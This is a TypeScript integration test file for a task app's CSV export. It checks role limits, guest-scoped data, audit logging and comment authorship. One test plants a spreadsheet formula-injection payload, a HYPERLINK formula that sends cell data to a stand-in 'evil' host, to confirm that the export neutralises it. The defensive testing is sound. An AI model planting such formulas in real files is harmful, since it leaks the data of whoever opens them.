// Phase 15 B against real Postgres and the parity seed, through the real
// routes (tests/db/tokens.test.ts is the token half).
// - SEC-20: the CSV export is built on the server from the caller's scope
//   (a guest's holds only shared items), formula-neutralised, owners and
//   managers only
// - SEC-22: an export and a re-download are each audited
import { readFileSync } from "node:fs";
import { makeSignature } from "better-auth/crypto";
import { and, eq, isNull } from "drizzle-orm";
import { afterAll, beforeAll, beforeEach, describe, expect, it } from "vitest";
import { closePool, getDb } from "@/db/client";
import * as schema from "@/db/schema";
import { deleteWorkspace, insertRows } from "@/db/seed/db";
import { SEED_WORKSPACE_ID, seedToRows, type SeedFile } from "@/db/seed/mapping";

const hasDb = !!process.env.DATABASE_URL;
if (!hasDb && process.env.REQUIRE_DB === "1") throw new Error("REQUIRE_DB=1 but DATABASE_URL is not set");

const ORIGIN = "https://tasky.test";
Object.assign(process.env, {
  BETTER_AUTH_URL: ORIGIN,
  BETTER_AUTH_SECRET: "test-only-secret-0123456789abcdef0123456789abcdef",
  GOOGLE_CLIENT_ID: "fake",
  GOOGLE_CLIENT_SECRET: "fake",
});

const { getAuth } = await import("@/server/auth");
const { setPublisher } = await import("@/server/events");
const { membershipFor } = await import("@/server/policy");
const { buildExport } = await import("@/server/exports");
const snapshotRoute = await import("@/app/api/w/[ws]/snapshot/route");
const exportsRoute = await import("@/app/api/w/[ws]/exports/route");
const mutationRoute = await import("@/app/api/w/[ws]/m/[name]/route");

const SLUG = "noor-studio";
const WS = SEED_WORKSPACE_ID;
const db = () => getDb();
const OWNER = "demo-omar";
const MANAGER = "demo-amina";
const MEMBER = "demo-yusuf";
const GUEST = "demo-ibrahim";
const WEBSITE = "r4x8b3nf6a";

const cookies: Record<string, string> = {};
const emails: Record<string, string> = {};
async function cookieFor(userId: string): Promise<string> {
  const ctx = await getAuth().$context;
  const session = await ctx.internalAdapter.createSession(userId);
  if (!session) throw new Error(`no session for ${userId}`);
  return `${ctx.authCookies.sessionToken.name}=${encodeURIComponent(`${session.token}.${await makeSignature(session.token, ctx.secret)}`)}`;
}
const params = <T>(p: T) => ({ params: Promise.resolve(p) });
const json = async (res: Response) => (await res.json()) as Record<string, unknown> & { ok?: boolean; error?: string; result?: unknown };

async function call(who: string, name: string, body: unknown, headers: Record<string, string> = {}) {
  const res = await mutationRoute.POST(
    new Request(`${ORIGIN}/api/w/${SLUG}/m/${name}`, { method: "POST", headers: { "content-type": "application/json", origin: ORIGIN, cookie: cookies[who] ?? "", ...headers }, body: JSON.stringify(body) }),
    params({ ws: SLUG, name }),
  );
  return { status: res.status, body: await json(res) };
}
const getSnapshot = (headers: Record<string, string>) => snapshotRoute.GET(new Request(`${ORIGIN}/api/w/${SLUG}/snapshot`, { headers }), params({ ws: SLUG }));

const audits = (action: string) => db().select().from(schema.auditLog).where(and(eq(schema.auditLog.workspaceId, WS), eq(schema.auditLog.action, action)));

describe.skipIf(!hasDb)("Phase 15: export", () => {
  async function reseed() {
    const seed = JSON.parse(readFileSync("fixtures/seed.json", "utf8")) as SeedFile;
    await deleteWorkspace(db(), WS);
    await insertRows(db(), seedToRows(seed).rows);
    for (const uid of [OWNER, MANAGER, MEMBER, GUEST]) cookies[uid] = await cookieFor(uid);
    for (const m of await db().select().from(schema.memberships).where(eq(schema.memberships.workspaceId, WS))) if (m.userId) emails[m.userId] = m.email;
  }
  beforeAll(() => setPublisher(() => undefined));
  beforeEach(reseed);
  afterAll(async () => {
    setPublisher(undefined);
    await closePool();
  });

  describe("SEC-20: export", () => {
    const projectsOf = async (who: string) => ((await json(await getSnapshot({ cookie: cookies[who] }))) as { projects: { id: string }[] }).projects.map((p) => p.id);

    it("is owners' and managers' only, neutralises formulas, adds a History row and is audited", async () => {
      const [task] = await db().select().from(schema.tasks).where(and(eq(schema.tasks.projectId, WEBSITE), isNull(schema.tasks.deletedAt))).limit(1);
      await db().update(schema.tasks).set({ name: '=HYPERLINK("https://evil/?"&A1)' }).where(eq(schema.tasks.id, task.id));
      for (const who of [MEMBER, GUEST]) expect((await call(who, "export.run", { projects: [WEBSITE], extras: [] })).status, who).toBe(403);
      const res = await call(OWNER, "export.run", { projects: [WEBSITE], extras: ["time", "comments"] });
      expect(res.status).toBe(200);
      const file = res.body.result as { name: string; text: string; entry: { id: string; total: number } };
      expect(file.name).toMatch(/^tasky-export-\d{4}-\d{2}-\d{2}\.csv$/);
      const lines = file.text.split("\r\n");
      expect(lines[0]).toBe("Type,Task,Project,Status,Person,Date,Details");
      expect(file.text).toContain(`"'=HYPERLINK(""https://evil/?""&A1)"`);
      expect(file.text).not.toMatch(/(^|,)=HYPERLINK/m);
      expect(file.entry.total).toBe(lines.length - 1);
      const [row] = await db().select().from(schema.imports).where(eq(schema.imports.id, file.entry.id));
      expect(row).toMatchObject({ kind: "export", by: OWNER, status: "done" });
      expect(row.meta).toMatchObject({ parts: ["tasks", "time", "comments"], projects: [`pj:${WEBSITE}`] });
      expect(await audits("export.run")).toHaveLength(1);
      // The History lists it; the re-download is audited too.
      const list = (await json(await exportsRoute.GET(new Request(`${ORIGIN}/api/w/${SLUG}/exports`, { headers: { cookie: cookies[OWNER] } }), params({ ws: SLUG })))) as { history: { id: string }[] };
      expect(list.history[0].id).toBe(file.entry.id);
      expect((await call(MANAGER, "export.download", { id: file.entry.id })).status).toBe(200);
      expect(await audits("export.download")).toHaveLength(1);
    });

    it("names Claude for a comment an AI run wrote, and nobody for a former member's", async () => {
      const [task] = await db().select().from(schema.tasks).where(and(eq(schema.tasks.projectId, WEBSITE), isNull(schema.tasks.deletedAt))).limit(1);
      await db().insert(schema.aiRuns).values({ id: "csv-run", workspaceId: WS, projectId: WEBSITE, taskId: task.id, statusId: "progress", state: "succeeded", startedBy: OWNER });
      const row = { workspaceId: WS, taskId: task.id };
      await db().insert(schema.comments).values([
        { ...row, id: "csv-1", html: "<p>The plan</p>", runId: "csv-run" },
        { ...row, id: "csv-2", html: "<p>An old remark</p>" },
        { ...row, id: "csv-3", html: "<p>A remark</p>", authorId: OWNER },
      ]);
      const { rows } = await buildExport((await membershipFor(OWNER, SLUG))!, [WEBSITE], ["comments"]);
      const by = (text: string) => rows.comments.find((c) => c.text === text)?.person;
      expect([by("The plan"), by("An old remark")]).toEqual(["Claude", ""]);
      expect(by("A remark")).toMatch(/Omar/);
    });

    it("drops projects the caller can't open; nothing left is a 403", async () => {
      const managerProjects = await projectsOf(MANAGER);
      const hidden = (await db().select({ id: schema.projects.id }).from(schema.projects).where(eq(schema.projects.workspaceId, WS))).map((p) => p.id).filter((id) => !managerProjects.includes(id));
      if (hidden.length) expect((await call(MANAGER, "export.run", { projects: hidden, extras: [] })).status).toBe(403);
      expect((await call(MANAGER, "export.run", { projects: ["zzzzzzzzzz"], extras: [] })).status).toBe(403);
    });

    it("a guest's export holds only the items shared with them", async () => {
      const guest = (await membershipFor(GUEST, SLUG))!;
      const owner = (await membershipFor(OWNER, SLUG))!;
      const all = (await db().select({ id: schema.projects.id }).from(schema.projects).where(eq(schema.projects.workspaceId, WS))).map((p) => p.id);
      const shared = new Set(await projectsOf(GUEST));
      const asGuest = await buildExport(guest, all, ["time", "comments"]);
      const asOwner = await buildExport(owner, all, ["time", "comments"]);
      expect(asGuest.keys.every((k) => shared.has(k.slice(3)))).toBe(true);
      expect(asGuest.keys.length).toBeLessThan(asOwner.keys.length);
      const guestSnap = (await json(await getSnapshot({ cookie: cookies[GUEST] }))) as { tasks: Record<string, { name: string }>; people: { name: string }[] };
      const names = new Set(Object.values(guestSnap.tasks).map((t) => t.name));
      expect(asGuest.rows.tasks.every((t) => names.has(t.name))).toBe(true);
      expect(asGuest.rows.tasks.length).toBeLessThan(asOwner.rows.tasks.length);
      // People the guest can't see appear as blank, never by name.
      const people = new Set(["", ...guestSnap.people.map((p) => p.name)]);
      for (const r of [...asGuest.rows.time, ...asGuest.rows.comments]) expect(people.has(r.person), r.person).toBe(true);
    });
  });
});
